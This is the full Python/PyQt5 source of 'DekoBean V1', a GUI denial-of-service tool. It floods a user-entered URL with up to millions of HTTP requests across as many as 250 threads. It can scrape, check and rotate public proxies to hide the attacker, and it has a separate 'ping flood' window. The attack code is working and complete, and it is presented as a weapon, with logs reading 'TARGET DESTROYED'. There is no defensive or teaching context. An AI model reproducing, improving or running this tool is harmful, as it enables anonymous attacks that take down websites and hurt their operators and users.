import sys
import os
import math
import re
import shutil
import requests
from requests.adapters import HTTPAdapter
import random
import threading
import subprocess
import platform
import time
import json
from datetime import datetime
from PyQt5.QtWidgets import (
    QApplication,
    QMainWindow,
    QVBoxLayout,
    QWidget,
    QLabel,
    QLineEdit,
    QPushButton,
    QTextEdit,
    QCheckBox,
    QComboBox,
    QProgressBar,
    QAction,
    QActionGroup,
    QDialog,
    QHBoxLayout,
    QFileDialog,
)
from PyQt5.QtCore import Qt, QThread, pyqtSignal, QRect, QSettings, QPointF
from PyQt5.QtGui import QPixmap, QPainter, QPainterPath, QPen, QColor, QFont

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BANNER_CACHE = os.path.join(SCRIPT_DIR, 'banner_cache.img')
BANNER_LOCAL = ['banner.png', 'banner.jpg', 'banner.jpeg', 'banner.webp', 'banner.gif']
APP_IMAGE_URL = 'https://i.ibb.co/4wFzb2sS/Screenshot-2026-11-10-170716.png'
PROXY_CHECK_URL = 'http://www.gstatic.com/generate_204'
PROXY_RE = re.compile(r'\b(?:\d{1,3}\.){3}\d{1,3}:\d{2,5}\b')
MAX_PROXY_CANDIDATES = 600

THEMES = {
    'Purple': dict(
        bg='#07000E', fg='#F3E8FF', label='#B14DFF', input_bg='#12001F',
        input_text='#C77DFF', log='#C77DFF', btn_bg='#22003A', btn_text='#F3E8FF',
        btn_border='#B14DFF', error='#FF3355', credit='#C77DFF', accent='#B14DFF',
    ),
    'Matrix': dict(
        bg='#000600', fg='#D8FFD8', label='#00FF41', input_bg='#0A140A',
        input_text='#00FF41', log='#66FF99', btn_bg='#062006', btn_text='#D8FFD8',
        btn_border='#00FF41', error='#FF3B3B', credit='#66FF99', accent='#00FF41',
    ),
    'Cyber': dict(
        bg='#01060E', fg='#D8F6FF', label='#00D9FF', input_bg='#061421',
        input_text='#00D9FF', log='#66E8FF', btn_bg='#032030', btn_text='#D8F6FF',
        btn_border='#00D9FF', error='#FF4D6D', credit='#66E8FF', accent='#00D9FF',
    ),
    'Amber': dict(
        bg='#0A0600', fg='#FFE8C2', label='#FFA500', input_bg='#170E00',
        input_text='#FFA500', log='#FFC04D', btn_bg='#261400', btn_text='#FFE8C2',
        btn_border='#FFA500', error='#FF5252', credit='#FFC04D', accent='#FFA500',
    ),
    'Void': dict(
        bg='#0C0008', fg='#FFE6F7', label='#FF3DCB', input_bg='#1A0012',
        input_text='#FF3DCB', log='#FF8ADC', btn_bg='#2A001E', btn_text='#FFE6F7',
        btn_border='#FF3DCB', error='#FF3355', credit='#FF8ADC', accent='#FF3DCB',
    ),
    'Ice': dict(
        bg='#05070F', fg='#E8F4FF', label='#4FD1FF', input_bg='#0B1220',
        input_text='#BFE9FF', log='#7FE3FF', btn_bg='#0A2540', btn_text='#E8F4FF',
        btn_border='#4FD1FF', error='#FF5C7A', credit='#7FE3FF', accent='#4FD1FF',
    ),
    'Paper': dict(
        bg='#F2F2F0', fg='#141414', label='#B3121F', input_bg='#FFFFFF',
        input_text='#141414', log='#8A0E18', btn_bg='#E4E4E0', btn_text='#141414',
        btn_border='#B3121F', error='#B3121F', credit='#8A0E18', accent='#B3121F',
    ),
}

QSS_TEMPLATE = """
QMainWindow, QDialog { background:@bg; color:@fg; font-family:'Courier New'; }
QMainWindow { border:1px solid @label; }
QLabel { color:@label; font-family:'Courier New'; font-weight:bold; }
QLabel#title { font-size:48px; color:@label; }
QLabel#subtitle { font-size:22px; color:@label; }
QLabel#credit { color:@credit; font-size:16px; }
QLabel#byline { color:@fg; font-size:16px; }
QLabel#banner { border:2px solid @label; background:@input_bg; }
QLineEdit, QComboBox, QTextEdit {
    background:@input_bg; color:@input_text; border:1px solid @label;
    padding:8px; border-radius:4px;
}
QLineEdit[bad="true"] { border:2px solid @error; background:@input_bg; }
QTextEdit#log { color:@log; border:2px solid @label; }
QPushButton {
    background:@btn_bg; color:@btn_text; font-weight:bold;
    border:2px solid @btn_border; padding:8px 15px; border-radius:4px;
}
QPushButton:hover { background:@btn_border; color:@bg; }
QPushButton:pressed { background:@bg; }
QPushButton:disabled { background:@input_bg; color:@label; border:1px solid @label; }
QPushButton#stop { background:@input_bg; color:@btn_text; border:2px solid @label; }
QCheckBox { color:@label; font-family:'Courier New'; }
QProgressBar {
    border:1px solid @label; border-radius:5px; text-align:center;
    background:@input_bg; color:@log;
}
QProgressBar::chunk { background:@accent; border-radius:5px; }
QMenuBar { background:@bg; color:@label; }
QMenuBar::item:selected { background:@label; color:@bg; }
QMenu { background:@input_bg; color:@label; border:1px solid @label; }
QMenu::item:selected { background:@label; color:@bg; }
QMenu::item:checked { color:@accent; }
"""


def build_qss(theme):
    out = QSS_TEMPLATE
    for key, value in theme.items():
        out = out.replace('@' + key, value)
    return out


USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.142 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5_0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.142 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.142 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/115.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14.5; rv:126.0) Gecko/20100101 Firefox/126.0',
]
PROXY_APIS = [
    'https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all',
    'https://openproxy.space/list/http',
    'https://proxylist.geonode.com/api/proxy-list?limit=100&page=1&sort_by=lastChecked&sort_type=desc',
    'https://www.proxy-list.download/api/v1/get?type=http',
    'http://pubproxy.com/api/proxy?limit=5&format=json&type=http',
    'https://api.getproxylist.com/v1/proxy/random?type=http',
    'https://proxy11.com/api/proxy-list?type=http',
]


def scrape_proxies():
    found = set()
    for api in PROXY_APIS:
        try:
            response = requests.get(
                api, timeout=10, headers={'User-Agent': random.choice(USER_AGENTS)}
            )
            if response.status_code != 200:
                continue
            text = response.text
            try:
                data = json.loads(text)
            except json.JSONDecodeError:
                data = None
            items = []
            if isinstance(data, dict):
                if data.get('ip') and data.get('port'):
                    items = [data]
                else:
                    inner = data.get('data') or data.get('proxy') or []
                    items = inner if isinstance(inner, list) else [inner]
            elif isinstance(data, list):
                items = data
            for item in items:
                if isinstance(item, dict) and item.get('ip') and item.get('port'):
                    found.add(f"{item['ip']}:{item['port']}")
            found.update(PROXY_RE.findall(text))
        except requests.RequestException as e:
            print(f'Error fetching proxies from {api}: {e}')
    return list(found)


def validate_proxy(proxy, timeout=3):
    try:
        response = requests.get(
            PROXY_CHECK_URL,
            proxies={'http': f'http://{proxy}', 'https': f'http://{proxy}'},
            timeout=timeout,
        )
        return response.status_code < 400
    except requests.RequestException:
        return False


class AttackThread(QThread):
    log_signal = pyqtSignal(str)
    update_progress = pyqtSignal(int)

    def __init__(self, url, num_requests, attack_mode, use_proxy):
        super().__init__()
        self.url = url
        self.num_requests = num_requests
        self.attack_mode = attack_mode
        self.use_proxy = use_proxy
        self.proxies = []
        self.valid_proxies = []
        self._proxy_lock = threading.Lock()
        self.running = True
        self._stop = threading.Event()
        self.current_requests_sent = 0
        self._lock = threading.Lock()
        self._last_emit = 0.0
        self._local = threading.local()

    def create_session(self):
        session = requests.Session()
        session.headers.update({'User-Agent': random.choice(USER_AGENTS)})
        adapter = HTTPAdapter(pool_connections=4, pool_maxsize=4, max_retries=0)
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        return session

    def session(self):
        session = getattr(self._local, 'session', None)
        if session is None:
            session = self.create_session()
            self._local.session = session
        return session

    def run(self):
        self.log_signal.emit(f'DekoBean V1 ACTIVATED! TARGET LOCKED! MODE: {self.attack_mode}')
        if self.use_proxy:
            self.log_signal.emit('Fetching proxies from APIs in background...')
            threading.Thread(target=self.load_and_validate_proxies, daemon=True).start()

        batch_config = {
            'Spy':       {'threads': 10,  'delay': 0.5,  'timeout': 4.0},
            'Normal':    {'threads': 40,  'delay': 0.15, 'timeout': 3.0},
            'Aggresive': {'threads': 120, 'delay': 0.05, 'timeout': 2.0},
            'Overkill':  {'threads': 250, 'delay': 0.0,  'timeout': 1.5},
        }
        config = batch_config.get(self.attack_mode, batch_config['Normal'])

        workers = [
            threading.Thread(target=self.worker, args=(config,), daemon=True)
            for _ in range(config['threads'])
        ]
        for w in workers:
            w.start()
        for w in workers:
            w.join()

        self._stop.set()
        if self.running:
            self.log_signal.emit(
                f'\nDekoBean V1 COMPLETE. {self.current_requests_sent} requests sent. '
                f'TARGET DESTROYED.'
            )
            self.update_progress.emit(100)

    def worker(self, config):
        while not self._stop.is_set():
            with self._lock:
                if self.current_requests_sent >= self.num_requests:
                    return
                self.current_requests_sent += 1
                sent = self.current_requests_sent

            proxy = None
            if self.use_proxy:
                with self._proxy_lock:
                    if self.valid_proxies:
                        proxy = random.choice(self.valid_proxies)

            self.send_request(self.session(), proxy, config['timeout'])

            now = time.time()
            if now - self._last_emit >= 0.1:
                self._last_emit = now
                self.update_progress.emit(int(sent / self.num_requests * 100))
                self.log_signal.emit(
                    f"[{datetime.now().strftime('%H:%M:%S')}] Sent {sent}/"
                    f'{self.num_requests} requests (Mode: {self.attack_mode})'
                )

            if config['delay']:
                time.sleep(config['delay'])

    def load_and_validate_proxies(self):
        proxies = scrape_proxies()
        if not proxies:
            self.log_signal.emit('No proxies found.')
            return
        self.log_signal.emit(f'Found {len(proxies)} proxies. Validating concurrently...')
        candidates = proxies[:MAX_PROXY_CANDIDATES]
        lock = threading.Lock()

        def check(proxy):
            if validate_proxy(proxy):
                with lock:
                    self.valid_proxies.append(proxy)

        threads = [
            threading.Thread(target=check, args=(p,), daemon=True) for p in candidates
        ]
        for t in threads:
            t.start()
        for t in threads:
            t.join(timeout=5)
        self.log_signal.emit(f'Validated {len(self.valid_proxies)} working proxies.')

    def send_request(self, session, proxy, timeout):
        proxies = (
            {'http': f'http://{proxy}', 'https': f'http://{proxy}'} if proxy else None
        )
        try:
            session.get(
                self.url,
                proxies=proxies,
                timeout=(timeout, timeout),
                allow_redirects=False,
            )
        except requests.RequestException:
            if proxy:
                with self._proxy_lock:
                    if proxy in self.valid_proxies:
                        self.valid_proxies.remove(proxy)

    def stop(self):
        self.running = False
        self._stop.set()
        self.log_signal.emit('\nDekoBean V1 HALTED BY User. TARGET IS ALREADY GONE.')


class PingWorker(QThread):
    output = pyqtSignal(str)
    error = pyqtSignal(str)
    finished = pyqtSignal()

    def __init__(self, target, count):
        super().__init__()
        self.target = target
        self.count = count
        self._is_running = True
        self.process = None

    def run(self):
        try:
            clean_target = (
                self.target.replace('https://', '').replace('http://', '').split('/')[0]
            )
            if platform.system().lower() == 'windows':
                command = ['ping', '-n', str(self.count), '-w', '1000', clean_target]
            else:
                command = ['ping', '-c', str(self.count), '-W', '1', clean_target]
            self.process = subprocess.Popen(
                command,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                universal_newlines=True,
                encoding='utf-8',
                errors='replace',
                bufsize=1,
            )
            for output_line in self.process.stdout:
                if not self._is_running:
                    break
                if output_line.strip():
                    self.output.emit(output_line.strip())
            if not self._is_running:
                self.process.terminate()
            try:
                self.process.wait(timeout=3)
            except subprocess.TimeoutExpired:
                self.process.kill()
        except Exception as e:
            self.error.emit(f'Fatal error: {str(e)}')
        finally:
            self.finished.emit()

    def stop(self):
        self._is_running = False
        if self.process and self.process.poll() is None:
            self.process.terminate()


class PingWindow(QDialog):
    def __init__(self, theme):
        super().__init__()
        self.setWindowTitle('DekoBean V1 – PING MIR DEN ARSCH')
        self.setGeometry(300, 300, 600, 400)
        self.apply_theme(theme)
        layout = QVBoxLayout()
        title = QLabel('DekoBean V1 – PINGER Deko')
        title.setObjectName('subtitle')
        title.setAlignment(Qt.AlignCenter)
        layout.addWidget(title)
        input_layout = QHBoxLayout()
        self.target_label = QLabel('TARGET:')
        self.target_input = QLineEdit()
        self.target_input.setPlaceholderText('example.com or 8.8.8.8')
        self.count_label = QLabel('PINGS:')
        self.count_input = QLineEdit('1000')
        self.count_input.setFixedWidth(60)
        input_layout.addWidget(self.target_label)
        input_layout.addWidget(self.target_input)
        input_layout.addWidget(self.count_label)
        input_layout.addWidget(self.count_input)
        button_layout = QHBoxLayout()
        self.ping_button = QPushButton('UNLEASH PING FLOOD')
        self.ping_button.clicked.connect(self.start_ping)
        self.stop_button = QPushButton('STOP')
        self.stop_button.setEnabled(False)
        self.stop_button.clicked.connect(self.stop_ping)
        self.clear_button = QPushButton('CLEAR')
        self.clear_button.clicked.connect(self.clear_output)
        button_layout.addWidget(self.ping_button)
        button_layout.addWidget(self.stop_button)
        button_layout.addWidget(self.clear_button)
        self.output = QTextEdit()
        self.output.setReadOnly(True)
        layout.addLayout(input_layout)
        layout.addLayout(button_layout)
        layout.addWidget(self.output)
        self.setLayout(layout)
        self.worker = None
        self.thread = None

    def apply_theme(self, theme):
        self.setStyleSheet(build_qss(theme))

    def start_ping(self):
        if self.worker is not None:
            return
        target = self.target_input.text().strip()
        count = self.count_input.text().strip()
        if not target:
            self.output.append('ERROR: Enter a target (e.g., example.com)!')
            return
        try:
            count = int(count)
            if count <= 0:
                raise ValueError
        except ValueError:
            self.output.append('ERROR: Invalid ping count! Must be a positive number.')
            return
        self.output.clear()
        self.output.append(
            f'DekoBean V1 PING FLOOD STARTED By User: {target} ({count} pings)\n'
        )
        self.ping_button.setEnabled(False)
        self.stop_button.setEnabled(True)
        self.target_input.setEnabled(False)
        self.count_input.setEnabled(False)
        self.worker = PingWorker(target, count)
        self.thread = QThread()
        self.worker.moveToThread(self.thread)
        self.thread.started.connect(self.worker.run)
        self.worker.finished.connect(self.thread.quit)
        self.worker.finished.connect(self.worker.deleteLater)
        self.worker.output.connect(self.output.append)
        self.worker.error.connect(lambda msg: self.output.append(msg))
        self.thread.finished.connect(self.on_ping_finished)
        self.thread.finished.connect(self.thread.deleteLater)
        self.thread.start()

    def stop_ping(self):
        if self.worker:
            self.worker.stop()
        self.output.append('\nDekoBean V1 PING FLOOD STOPPED BY User')

    def on_ping_finished(self):
        self.ping_button.setEnabled(True)
        self.stop_button.setEnabled(False)
        self.target_input.setEnabled(True)
        self.count_input.setEnabled(True)
        self.worker = None
        self.thread = None

    def clear_output(self):
        self.output.clear()

    def closeEvent(self, event):
        if self.worker:
            self.worker.stop()
        if self.thread and self.thread.isRunning():
            self.thread.quit()
            self.thread.wait(3000)
        super().closeEvent(event)


class MainWindow(QMainWindow):
    banner_ready = pyqtSignal(bytes)

    def __init__(self):
        super().__init__()
        self.setWindowTitle('DekoBean V1 – by Deko')
        self.setGeometry(200, 200, 700, 850)
        self.settings = QSettings('DekoBean', 'V1')
        saved = self.settings.value('theme', 'Purple')
        if saved == 'Blood':
            saved = 'Purple'
        self.current_theme = saved if saved in THEMES else 'Purple'

        central_widget = QWidget()
        self.setCentralWidget(central_widget)
        layout = QVBoxLayout()

        menu_bar = self.menuBar()
        tools_menu = menu_bar.addMenu('Tools')
        ping_action = QAction('DekoBean V1 – Pinger', self)
        ping_action.triggered.connect(self.open_ping_window)
        tools_menu.addAction(ping_action)
        tools_menu.addSeparator()
        load_action = QAction('Load picture...', self)
        load_action.triggered.connect(self.choose_banner)
        tools_menu.addAction(load_action)
        reset_action = QAction('Reset picture', self)
        reset_action.triggered.connect(self.reset_banner)
        tools_menu.addAction(reset_action)

        theme_menu = menu_bar.addMenu('Theme')
        group = QActionGroup(self)
        group.setExclusive(True)
        for name in THEMES:
            act = QAction(name, self, checkable=True)
            act.setChecked(name == self.current_theme)
            act.triggered.connect(lambda _checked, n=name: self.apply_theme(n))
            group.addAction(act)
            theme_menu.addAction(act)

        title = QLabel('DekoBean V1')
        title.setObjectName('title')
        title.setAlignment(Qt.AlignCenter)
        layout.addWidget(title)

        self.image_label = QLabel()
        self.image_label.setObjectName('banner')
        self.image_label.setAlignment(Qt.AlignCenter)
        self.image_label.setFixedSize(350, 350)
        layout.addWidget(self.image_label, alignment=Qt.AlignCenter)

        self.credit_label = QLabel('')
        self.credit_label.setObjectName('credit')
        self.credit_label.setAlignment(Qt.AlignCenter)
        layout.addWidget(self.credit_label, alignment=Qt.AlignCenter)

        self.Deko_label = QLabel('by Deko')
        self.Deko_label.setObjectName('byline')
        self.Deko_label.setAlignment(Qt.AlignCenter)
        layout.addWidget(self.Deko_label, alignment=Qt.AlignCenter)

        self.log_output = QTextEdit()
        self.log_output.setObjectName('log')
        self.log_output.setReadOnly(True)
        layout.addWidget(self.log_output)

        self.url_label = QLabel('TARGET URL:')
        self.url_input = QLineEdit()
        self.url_input.setPlaceholderText('https://example.com')
        self.url_input.textChanged.connect(self.validate_url_input)
        layout.addWidget(self.url_label)
        layout.addWidget(self.url_input)

        self.requests_label = QLabel('NUMBER OF REQUESTS:')
        self.requests_input = QLineEdit()
        self.requests_input.setPlaceholderText('1000000')
        self.requests_input.textChanged.connect(self.validate_requests_input)
        layout.addWidget(self.requests_label)
        layout.addWidget(self.requests_input)

        self.mode_label = QLabel('Deko MODES:')
        self.mode_selector = QComboBox()
        self.mode_selector.addItems(['Spy', 'Normal', 'Aggresive', 'Overkill'])
        layout.addWidget(self.mode_label)
        layout.addWidget(self.mode_selector)

        self.use_proxy = QCheckBox('AUTO-FETCH PROXIES (Dekos Proxys)')
        self.use_proxy.setChecked(True)
        layout.addWidget(self.use_proxy)

        self.progress_bar = QProgressBar()
        self.progress_bar.setValue(0)
        layout.addWidget(self.progress_bar)

        self.start_button = QPushButton('UNLEASH DekoBean V1')
        self.start_button.clicked.connect(self.start_attack)
        layout.addWidget(self.start_button)

        self.stop_button = QPushButton('Stop DDoS')
        self.stop_button.setObjectName('stop')
        self.stop_button.setEnabled(False)
        self.stop_button.clicked.connect(self.stop_attack)
        layout.addWidget(self.stop_button)

        central_widget.setLayout(layout)

        self.attack_thread = None
        self.ping_window = None
        self.banner_ready.connect(self.set_banner)

        self.apply_theme(self.current_theme)
        self.load_banner()

    # ---------------- theme ----------------
    def apply_theme(self, name):
        if name not in THEMES:
            return
        self.current_theme = name
        self.setStyleSheet(build_qss(THEMES[name]))
        self.settings.setValue('theme', name)
        if self.ping_window:
            self.ping_window.apply_theme(THEMES[name])
        if not self.image_label.pixmap() or self.image_label.property('placeholder'):
            self.draw_placeholder()

    # ---------------- banner ----------------
    def load_banner(self):
        self.draw_placeholder()
        for name in BANNER_LOCAL:
            path = os.path.join(SCRIPT_DIR, name)
            if os.path.isfile(path) and self.apply_image_file(path):
                self.log_message(f'Banner loaded from {name}')
                return
        if os.path.isfile(BANNER_CACHE) and self.apply_image_file(BANNER_CACHE):
            self.log_message('Banner loaded from cache')
            return
        self.log_message('No banner file. Showing eye placeholder.')
        threading.Thread(
            target=self._fetch_banner, args=(APP_IMAGE_URL,), daemon=True
        ).start()

    def draw_placeholder(self):
        theme = THEMES[self.current_theme]
        size = 350
        pixmap = QPixmap(size, size)
        pixmap.fill(QColor(theme['input_bg']))
        painter = QPainter(pixmap)
        painter.setRenderHint(QPainter.Antialiasing)
        cx = cy = size / 2.0

        almond = QPainterPath()
        almond.moveTo(38.0, cy)
        almond.quadTo(cx, cy - 112.0, size - 38.0, cy)
        almond.quadTo(cx, cy + 112.0, 38.0, cy)
        almond.closeSubpath()
        painter.setPen(QPen(QColor(theme['accent']), 3))
        painter.setBrush(QColor(theme['bg']))
        painter.drawPath(almond)

        iris = QPainterPath()
        iris.addEllipse(QPointF(cx, cy), 64.0, 64.0)
        painter.setPen(Qt.NoPen)
        painter.setBrush(QColor(theme['label']))
        painter.drawPath(iris)

        painter.save()
        painter.setClipPath(iris)
        painter.setPen(QPen(QColor(theme['bg']), 1))
        for step in range(56):
            angle = step * (math.pi / 28.0)
            painter.drawLine(
                QPointF(cx + math.cos(angle) * 22.0, cy + math.sin(angle) * 22.0),
                QPointF(cx + math.cos(angle) * 64.0, cy + math.sin(angle) * 64.0),
            )
        painter.restore()

        painter.setPen(Qt.NoPen)
        painter.setBrush(QColor(theme['bg']))
        painter.drawEllipse(QPointF(cx, cy), 23.0, 23.0)

        painter.setBrush(QColor(theme['fg']))
        painter.drawEllipse(QPointF(cx - 21.0, cy - 23.0), 9.0, 9.0)
        painter.setBrush(QColor(theme['log']))
        painter.drawEllipse(QPointF(cx + 24.0, cy + 20.0), 4.0, 4.0)

        painter.setPen(QColor(theme['log']))
        painter.setFont(QFont('Courier New', 10, QFont.Bold))
        painter.drawText(QRect(0, 292, size, 24), Qt.AlignCenter, 'TOOLS > LOAD PICTURE')
        painter.end()

        self.image_label.setPixmap(pixmap)
        self.image_label.setProperty('placeholder', True)

    def set_banner_pixmap(self, pixmap):
        if pixmap.isNull():
            return False
        self.image_label.setPixmap(
            pixmap.scaled(350, 350, Qt.KeepAspectRatio, Qt.SmoothTransformation)
        )
        self.image_label.setProperty('placeholder', False)
        return True

    def apply_image_file(self, path):
        return self.set_banner_pixmap(QPixmap(path))

    def _fetch_banner(self, url):
        try:
            response = requests.get(url, timeout=10)
            if response.status_code != 200:
                self.log_message(f'Banner host returned {response.status_code}')
                return
            if not response.content:
                self.log_message('Banner host returned an empty body')
                return
            self.banner_ready.emit(response.content)
        except requests.RequestException as e:
            self.log_message(f'Remote banner unavailable ({e.__class__.__name__}) - keeping eye.')

    def set_banner(self, data):
        pixmap = QPixmap()
        if not pixmap.loadFromData(data) or pixmap.isNull():
            self.log_message('Banner data was not a readable image')
            return
        if self.set_banner_pixmap(pixmap):
            self.log_message('DekoBean V1 LOADED. READY FOR WAR')
            try:
                with open(BANNER_CACHE, 'wb') as handle:
                    handle.write(data)
            except OSError:
                pass

    def choose_banner(self):
        path, _ = QFileDialog.getOpenFileName(
            self, 'Choose picture', SCRIPT_DIR,
            'Images (*.png *.jpg *.jpeg *.webp *.gif *.bmp)'
        )
        if not path:
            return
        if not self.apply_image_file(path):
            self.log_message('That file could not be read as an image.')
            return
        try:
            shutil.copyfile(path, BANNER_CACHE)
        except OSError:
            pass
        self.log_message(f'Banner set from {os.path.basename(path)}')

    def reset_banner(self):
        if os.path.isfile(BANNER_CACHE):
            try:
                os.remove(BANNER_CACHE)
            except OSError:
                pass
        self.draw_placeholder()
        self.log_message('Banner reset to placeholder.')

    # ---------------- misc ----------------
    def open_ping_window(self):
        if self.ping_window is None:
            self.ping_window = PingWindow(THEMES[self.current_theme])
        self.ping_window.show()
        self.ping_window.raise_()

    def log_message(self, message):
        self.log_output.append(message)

    def _mark(self, widget, valid):
        widget.setProperty('bad', not valid)
        widget.style().unpolish(widget)
        widget.style().polish(widget)

    def validate_url_input(self):
        url = self.url_input.text().strip()
        self._mark(self.url_input, url.startswith('http://') or url.startswith('https://'))

    def validate_requests_input(self):
        text = self.requests_input.text().strip()
        self._mark(self.requests_input, text.isdigit() and int(text) > 0)

    def start_attack(self):
        url = self.url_input.text().strip()
        num_requests_str = self.requests_input.text().strip()
        if not url.startswith('http://') and not url.startswith('https://'):
            self.log_message('ERROR: Enter a valid target URL (e.g., https://example.com)!')
            return
        if not num_requests_str.isdigit() or int(num_requests_str) <= 0:
            self.log_message('ERROR: Invalid request count! Enter a positive number.')
            return
        num_requests = int(num_requests_str)
        attack_mode = self.mode_selector.currentText()
        use_proxy = self.use_proxy.isChecked()
        self.start_button.setEnabled(False)
        self.stop_button.setEnabled(True)
        self.url_input.setEnabled(False)
        self.requests_input.setEnabled(False)
        self.mode_selector.setEnabled(False)
        self.use_proxy.setEnabled(False)
        self.progress_bar.setValue(0)
        self.log_output.clear()
        self.log_message('UNLEASHING DekoBean V1 – by Deko')
        self.attack_thread = AttackThread(url, num_requests, attack_mode, use_proxy)
        self.attack_thread.log_signal.connect(self.log_message)
        self.attack_thread.update_progress.connect(self.progress_bar.setValue)
        self.attack_thread.finished.connect(self.on_attack_finished)
        self.attack_thread.start()

    def stop_attack(self):
        if self.attack_thread and self.attack_thread.isRunning():
            self.attack_thread.stop()
            self.attack_thread.wait()
        self.log_message('DekoBean V1 STOPPED. TARGET IS IN RUINS.')

    def on_attack_finished(self):
        self.start_button.setEnabled(True)
        self.stop_button.setEnabled(False)
        self.url_input.setEnabled(True)
        self.requests_input.setEnabled(True)
        self.mode_selector.setEnabled(True)
        self.use_proxy.setEnabled(True)
        self.attack_thread = None

    def closeEvent(self, event):
        if self.attack_thread and self.attack_thread.isRunning():
            self.attack_thread.stop()
            self.attack_thread.wait(5000)
        if self.ping_window:
            self.ping_window.close()
        super().closeEvent(event)


if __name__ == '__main__':
    app = QApplication(sys.argv)
    window = MainWindow()
    window.show()
    sys.exit(app.exec_())
